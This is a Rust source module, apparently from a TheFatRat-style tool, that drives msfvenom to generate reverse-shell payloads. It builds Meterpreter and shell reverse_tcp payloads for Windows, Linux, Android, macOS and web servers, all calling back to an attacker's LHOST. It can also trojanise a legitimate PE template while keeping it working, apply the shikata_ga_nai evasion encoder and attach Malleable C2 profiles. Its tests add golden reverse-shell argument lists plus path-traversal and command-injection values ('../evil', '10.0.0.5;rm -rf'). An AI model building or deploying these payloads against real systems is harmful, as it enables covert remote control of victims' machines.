use std::ffi::OsString;
use std::io;
use std::path::{Path, PathBuf};

use serde::Serialize;
use serde_json::{json, Value};

use crate::config::RunContext;
use crate::error::{redact, FatratError};
use crate::exec;
use crate::spec::PayloadSpec;
use crate::tools;
use crate::verify::{self, ArtifactKind};

pub const DEP: &str = "msfvenom";

#[derive(Debug, Serialize)]
pub struct Artifact {
    pub path: PathBuf,
    pub kind: ArtifactKind,
    pub argv: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
}

impl Artifact {
    pub fn to_json(&self) -> Value {
        json!({
            "artifact": {
                "path": self.path,
                "kind": self.kind,
                "bytes": self.bytes,
                "sha256": self.sha256,
            },
            "argv": self.argv,
        })
    }
}

pub fn out_name(spec: &PayloadSpec) -> String {
    spec.out.clone().unwrap_or_else(|| spec.route.default_out())
}

pub fn to_argv(spec: &PayloadSpec) -> Result<Vec<OsString>, FatratError> {
    spec.validate()?;
    let route = spec.route.table();
    let mut argv: Vec<OsString> = vec!["-p".into(), route.payload.into()];
    if let Some(arch) = route.arch {
        argv.extend(["-a".into(), arch.into()]);
    }
    argv.push(format!("LHOST={}", spec.lhost).into());
    argv.push(format!("LPORT={}", spec.lport).into());
    if let Some(encoder) = spec.encoder {
        argv.extend(["-e".into(), encoder.msf_name().into()]);
    }
    if let Some(profile) = &spec.profile {
        if !route.payload.contains("reverse_http") {
            return Err(FatratError::Spec {
                field: "/profile".into(),
                value: spec.route.name().into(),
                reason: "MALLEABLEC2 only exists on the reverse HTTP(S) Meterpreter routes".into(),
            });
        }
        let profile = std::fs::canonicalize(profile).map_err(|_| FatratError::Spec {
            field: "/profile".into(),
            value: profile.display().to_string(),
            reason: "profile file does not exist".into(),
        })?;
        argv.push(format!("MALLEABLEC2={}", profile.display()).into());
    }
    if let Some(injection) = &spec.injection {
        if spec.route.table().format != "exe" {
            return Err(FatratError::Spec {
                field: "/injection".into(),
                value: spec.route.name().into(),
                reason: "template injection only applies to the exe routes".into(),
            });
        }
        let template =
            std::fs::canonicalize(&injection.template).map_err(|_| FatratError::Spec {
                field: "/injection/template".into(),
                value: injection.template.display().to_string(),
                reason: "template file does not exist".into(),
            })?;
        let head = std::fs::read(&template)?;
        if !head.starts_with(b"MZ") {
            return Err(FatratError::Spec {
                field: "/injection/template".into(),
                value: template.display().to_string(),
                reason: "template is not a PE (no MZ header)".into(),
            });
        }
        if let (Some(machine), Some(expected)) =
            (pe_machine(&head), route.arch.and_then(pe_machine_for_arch))
        {
            if machine != expected {
                return Err(FatratError::Spec {
                    field: "/injection/template".into(),
                    value: template.display().to_string(),
                    reason: format!(
                        "template architecture {machine:#06x} does not match the route architecture {expected:#06x}"
                    ),
                });
            }
        }
        argv.extend(["-x".into(), template.into_os_string()]);
        if injection.keep {
            argv.push("-k".into());
        }
    }
    argv.extend([
        "-f".into(),
        route.format.into(),
        "-o".into(),
        out_name(spec).into(),
    ]);
    Ok(argv)
}

/// PE machine of a template: 0x8664 = x86-64, 0x014c = x86.
fn pe_machine(data: &[u8]) -> Option<u16> {
    let offset = u32::from_le_bytes(data.get(0x3c..0x40)?.try_into().ok()?) as usize;
    let machine = data.get(offset + 4..offset + 6)?.try_into().ok()?;
    Some(u16::from_le_bytes(machine))
}

fn pe_machine_for_arch(arch: &str) -> Option<u16> {
    match arch {
        "x64" => Some(0x8664),
        "x86" => Some(0x014c),
        _ => None,
    }
}

pub async fn generate(
    ctx: &RunContext,
    spec: &PayloadSpec,
    dry_run: bool,
) -> Result<Artifact, FatratError> {
    let tool = tools::find(DEP)?;
    let bin = tool.resolve(ctx)?;
    let args = to_argv(spec)?;
    let kind = spec.route.table().kind;
    let path = ctx.out_dir.join(out_name(spec));
    let argv: Vec<String> = std::iter::once(bin.clone().into_os_string())
        .chain(args.iter().cloned())
        .map(|arg| redact(&arg.to_string_lossy()))
        .collect();
    if dry_run {
        return Ok(Artifact {
            path,
            kind,
            argv,
            bytes: None,
            sha256: None,
        });
    }
    exec::run(ctx, tool, &args).await?.checked()?;
    let staged = ctx.tempdir.path().join(out_name(spec));
    let verified = verify::verify_or_retain(ctx, &staged, kind)?;
    publish(&ctx.tempdir.path().join(out_name(spec)), &path)?;
    Ok(Artifact {
        path,
        kind,
        argv,
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    })
}

fn publish(staged: &Path, final_path: &Path) -> io::Result<()> {
    let name = final_path.file_name().unwrap_or_default();
    let tmp = final_path.with_file_name(format!(".{}.thetustrat-partial", name.to_string_lossy()));
    if let Err(e) = std::fs::rename(staged, &tmp) {
        if e.kind() != io::ErrorKind::CrossesDevices {
            return Err(e);
        }
        std::fs::copy(staged, &tmp)?;
    }
    std::fs::rename(&tmp, final_path)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn strings(argv: Vec<OsString>) -> Vec<String> {
        argv.iter()
            .map(|a| a.to_string_lossy().into_owned())
            .collect()
    }

    fn spec(route: crate::spec::RouteId, lhost: &str, lport: u16) -> PayloadSpec {
        PayloadSpec {
            route,
            lhost: lhost.parse().unwrap(),
            lport,
            encoder: None,
            out: None,
            injection: None,
            profile: None,
        }
    }

    #[test]
    fn golden_argv_per_route() {
        use crate::spec::RouteId::*;
        let cases: [(crate::spec::RouteId, &[&str]); 11] = [
            (
                WindowsX64Exe,
                &[
                    "-p",
                    "windows/x64/meterpreter/reverse_tcp",
                    "-a",
                    "x64",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "exe",
                    "-o",
                    "windows_x64_exe.exe",
                ],
            ),
            (
                WindowsX86Exe,
                &[
                    "-p",
                    "windows/meterpreter/reverse_tcp",
                    "-a",
                    "x86",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "exe",
                    "-o",
                    "windows_x86_exe.exe",
                ],
            ),
            (
                LinuxX64Elf,
                &[
                    "-p",
                    "linux/x64/shell_reverse_tcp",
                    "-a",
                    "x64",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "elf",
                    "-o",
                    "linux_x64_elf.elf",
                ],
            ),
            (
                AndroidApkRaw,
                &[
                    "-p",
                    "android/meterpreter/reverse_tcp",
                    "-a",
                    "dalvik",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "android_apk_raw.jar",
                ],
            ),
            (
                OsxMacho,
                &[
                    "-p",
                    "osx/x64/shell_reverse_tcp",
                    "-a",
                    "x64",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "macho",
                    "-o",
                    "osx_macho.macho",
                ],
            ),
            (
                WebPhp,
                &[
                    "-p",
                    "php/meterpreter/reverse_tcp",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "php",
                    "-o",
                    "web_php.php",
                ],
            ),
            (
                WebJsp,
                &[
                    "-p",
                    "java/jsp_shell_reverse_tcp",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "web_jsp.jsp",
                ],
            ),
            (
                WebWar,
                &[
                    "-p",
                    "java/jsp_shell_reverse_tcp",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "war",
                    "-o",
                    "web_war.war",
                ],
            ),
            (
                CmdSh,
                &[
                    "-p",
                    "cmd/unix/reverse_bash",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "cmd_sh.sh",
                ],
            ),
            (
                CmdPl,
                &[
                    "-p",
                    "cmd/unix/reverse_perl",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "cmd_pl.pl",
                ],
            ),
            (
                CmdPy,
                &[
                    "-p",
                    "cmd/unix/reverse_python",
                    "LHOST=10.0.0.5",
                    "LPORT=4444",
                    "-f",
                    "raw",
                    "-o",
                    "cmd_py.py",
                ],
            ),
        ];
        for (route, expected) in cases {
            assert_eq!(
                strings(to_argv(&spec(route, "10.0.0.5", 4444)).unwrap()),
                expected,
                "{route:?}"
            );
        }
    }

    #[test]
    fn encoder_host_and_custom_out_only_change_their_slots() {
        let mut s = spec(crate::spec::RouteId::CmdSh, "host.example", 1);
        assert_eq!(
            strings(to_argv(&s).unwrap()),
            [
                "-p",
                "cmd/unix/reverse_bash",
                "LHOST=host.example",
                "LPORT=1",
                "-f",
                "raw",
                "-o",
                "cmd_sh.sh"
            ]
        );
        s.encoder = Some(crate::spec::Encoder::ShikataGaNai);
        s.out = Some("custom.sh".into());
        assert_eq!(
            strings(to_argv(&s).unwrap()),
            [
                "-p",
                "cmd/unix/reverse_bash",
                "LHOST=host.example",
                "LPORT=1",
                "-e",
                "x86/shikata_ga_nai",
                "-f",
                "raw",
                "-o",
                "custom.sh"
            ]
        );
    }

    #[test]
    fn to_argv_refuses_invalid_specs() {
        let mut s = spec(crate::spec::RouteId::CmdSh, "10.0.0.5", 4444);
        s.out = Some("../evil".into());
        assert!(matches!(to_argv(&s), Err(FatratError::Spec { ref field, .. }) if field == "/out"));
        s.out = None;
        s.lport = 0;
        assert!(to_argv(&s).is_err());
        assert!(to_argv(&spec(crate::spec::RouteId::CmdSh, "10.0.0.5;rm -rf", 4444)).is_err());
    }
}

#[cfg(test)]
mod injection_tests {
    use super::*;
    use crate::spec::{Injection, Lhost, PayloadSpec, RouteId};

    fn spec(route: RouteId) -> PayloadSpec {
        PayloadSpec {
            route,
            lhost: Lhost::Ip("10.0.0.5".parse().unwrap()),
            lport: 4444,
            encoder: None,
            out: None,
            injection: None,
            profile: None,
        }
    }

    fn pe() -> (tempfile::TempDir, std::path::PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("template.exe");
        std::fs::write(&path, b"MZ fake template").unwrap();
        (dir, path)
    }

    #[test]
    fn template_injection_appends_x_and_k() {
        let (_dir, path) = pe();
        let mut spec = spec(RouteId::WindowsX64Exe);
        spec.injection = Some(Injection {
            template: path.clone(),
            keep: true,
        });
        let argv: Vec<String> = to_argv(&spec)
            .unwrap()
            .iter()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        let x = argv.iter().position(|a| a == "-x").unwrap();
        assert_eq!(
            argv[x + 1],
            std::fs::canonicalize(&path)
                .unwrap()
                .to_string_lossy()
                .to_string()
        );
        assert!(argv.contains(&"-k".to_owned()));
        assert!(argv[x] == "-x" && argv[x + 2] == "-k");
    }

    #[test]
    fn injection_requires_an_exe_route() {
        let (_dir, path) = pe();
        let mut spec = spec(RouteId::CmdSh);
        spec.injection = Some(Injection {
            template: path,
            keep: false,
        });
        assert!(matches!(
            to_argv(&spec),
            Err(FatratError::Spec { ref field, .. }) if field == "/injection"
        ));
    }

    #[test]
    fn injection_rejects_a_non_pe_template() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("not-pe.bin");
        std::fs::write(&path, b"plain text").unwrap();
        let mut spec = spec(RouteId::WindowsX64Exe);
        spec.injection = Some(Injection {
            template: path,
            keep: false,
        });
        assert!(to_argv(&spec).is_err());
    }

    #[test]
    fn lhost_auto_resolves_to_an_interface_address() {
        let resolved = crate::spec::resolve_lhost(Lhost::Host("auto".into())).unwrap();
        match resolved {
            Lhost::Ip(ip) => assert!(!ip.is_unspecified()),
            other => panic!("expected an IP, got {other}"),
        }
        let untouched = crate::spec::resolve_lhost(Lhost::Host("lab.example".into())).unwrap();
        assert_eq!(untouched, Lhost::Host("lab.example".into()));
    }
}
